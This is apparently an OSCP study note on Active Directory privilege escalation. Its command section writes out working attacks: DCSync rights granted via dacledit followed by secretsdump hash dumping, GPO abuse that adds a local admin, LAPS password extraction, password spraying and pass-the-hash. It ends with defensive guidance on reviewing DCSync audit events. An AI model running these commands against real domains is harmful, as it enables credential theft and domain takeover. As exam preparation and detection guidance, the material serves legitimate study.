---
title: Domain privileges and replication
description: Use BloodHound relationships to distinguish broad object control (GenericAll) from permission to change an ACL (WriteDACL).
tags:
  - oscp
  - academy
  - active-directory
  - privesc
  - persistence
  - gpo
  - laps
  - netexec
  - bloodhound
---
 
# Domain privileges and replication
 
> **Tool choice.** Use NetExec for initial SMB/LDAP inventory. Validate replication rights with directory audit records and approved directory tools.
 
[[OSCP/06-Active-Directory/README|Active Directory]] · [[OSCP/Reference/00-Study-Topics|Study topics]]
 
## Domain privilege escalation
 
Use BloodHound relationships to distinguish broad object control (GenericAll) from permission to change an ACL (WriteDACL). Review delegation, GPO ownership, local administrator password reuse and access to LAPS passwords.
 
## CLI — privilege escalation avenues
 
> **Placeholders:** `DOMAIN` = `domain.local`, `DC` = DC host/IP, `attacker`/`PASS` = your creds, `TARGET` = target host. Swap `-p PASS` for `-H <nthash>` to pass-the-hash.
 
### Object-control rights (GenericAll / WriteDACL / WriteOwner)
The abuse per right (Shadow Creds, ForceChangePassword, WriteDACL→DCSync, etc.) is in [[OSCP/06-Active-Directory/02-AD-Identity-and-ACL-Abuse|ACL abuse]]. Quick domain-level win when you hold **WriteDACL on the domain head**:
```bash
dacledit.py -action write -rights DCSync -principal attacker -target-dn 'DC=domain,DC=local' 'DOMAIN/attacker:PASS'
secretsdump.py -just-dc DOMAIN/attacker:PASS@DC
```
 
### GPO abuse (ownership or edit rights on a linked GPO)
Edit rights on a GPO = code execution on every computer/user in the OUs it's linked to.
```bash
# Linux — adds an immediate scheduled task (default: local admin)
pygpoabuse DOMAIN/attacker:PASS -gpo-id <GPO-GUID> \
  -command 'net localgroup administrators attacker /add'
```
```powershell
# Windows — SharpGPOAbuse
SharpGPOAbuse.exe --AddLocalAdmin --UserAccount attacker --GPOName "Vulnerable GPO"
SharpGPOAbuse.exe --AddComputerTask --TaskName "u" --Author DOMAIN\admin --Command "cmd.exe" --Arguments "/c net localgroup administrators attacker /add" --GPOName "Vulnerable GPO"
# applies at next refresh (~90 min) or: gpupdate /force on the victim
```
Find editable GPOs in BloodHound:
```cypher
MATCH p=(u)-[:GenericAll|GenericWrite|WriteDacl|WriteOwner]->(g:GPO) RETURN p
```
 
### LAPS — read the local admin password
If your principal can read `ms-Mcs-AdmPwd` (legacy) or the Windows LAPS attribute:
```bash
nxc ldap DC -u attacker -p PASS --laps                      # dump readable LAPS passwords
nxc smb TARGET -u attacker -p PASS --laps                   # authenticate using LAPS-read
python3 pyLAPS.py --action get -d DOMAIN -u attacker -p PASS
```
```powershell
Get-LAPSADPassword -Identity TARGET$ -AsPlainText           # Windows LAPS
Get-DomainObject TARGET$ -Properties ms-Mcs-AdmPwd          # PowerView (legacy LAPS)
```
Find LAPS readers in BloodHound:
```cypher
MATCH p=(g)-[:ReadLAPSPassword]->(c:Computer) RETURN p
```
 
### Local-admin password reuse & spraying
```bash
nxc ldap DC -u attacker -p PASS --pass-pol                  # READ lockout policy FIRST
nxc smb <SUBNET>/24 -u attacker -p PASS                     # look for (Pwn3d!) = local admin
nxc smb <SUBNET>/24 -u Administrator -H <localhash> --local-auth   # reuse a local SAM hash
nxc smb DC -u users.txt -p 'Season2025!' --continue-on-success    # spray (mind lockout!)
```
 
### Delegation (unconstrained / constrained / RBCD)
Enumerate and abuse via [[OSCP/06-Active-Directory/03-Kerberos-Certificates-Delegation|Kerberos, certs & delegation]]:
```bash
findDelegation.py DOMAIN/attacker:PASS -dc-ip DC
```
 
## Domain control
 
Protect the directory database (ntds.dit), backups and krbtgt key. Include privileged sessions, group membership changes and persistent policy changes in incident reviews. Offensive paths to these: [[OSCP/06-Active-Directory/10-NTDS-dit-Backups|NTDS.dit backups]] and [[OSCP/06-Active-Directory/08-Golden-Ticket|Golden Ticket]] (krbtgt).
 
## DCSync and DCShadow
 
[[OSCP/06-Active-Directory/12-DCSync|DCSync]] misuses directory replication rights to read secrets through MS-DRSR. Review delegated rights as well as administrators. Compare sources with approved controllers and synchronization systems. Investigate unexpected workstation requests.
 
[[OSCP/06-Active-Directory/13-DCShadow|DCShadow]] introduces unauthorized directory changes through a rogue replication source. Check for unexpected controller registrations and verify which changes reached legitimate controllers.
 
## Directory audit review
 
Use Windows PowerShell with the same [[OSCP/06-Active-Directory/07-Kerberos-Study-Notes#Kerberos event review|exported DC Security log]]. This example runs independently and returns metadata for the latest 20 matching records.
 
```powershell
# NXC quick reference: nxc ldap --help
Get-WinEvent -FilterHashtable @{Path='.\DC-Security.evtx'; Id=4662} -MaxEvents 20 | Select-Object TimeCreated, MachineName, RecordId  # Directory access audit records
```
 
**Event 4662 covers many directory operations.** The machine name identifies the system that logged the event. To establish the source, correlate the subject logon ID with a matching logon event on that DC, when available.
 
1. Review the subject, object, access type and properties in the original event. Determine whether the operation involved replication rights.
2. Compare the account and source with the approved inventory of domain controllers and synchronization services. Record the relevant delegation or exception.
3. If the source is unexpected, preserve the event record IDs, timestamps and corroborating logs for investigation. A single event does not prove that secrets were extracted.
 
An empty export can reflect missing audit policy, object auditing or retention. Keep missing evidence separate from a confirmed absence of activity.
 
## Related
 
- [[OSCP/06-Active-Directory/02-AD-Identity-and-ACL-Abuse]]
- [[OSCP/06-Active-Directory/04-Name-Resolution-Poisoning|Name-resolution poisoning & relay]]
 
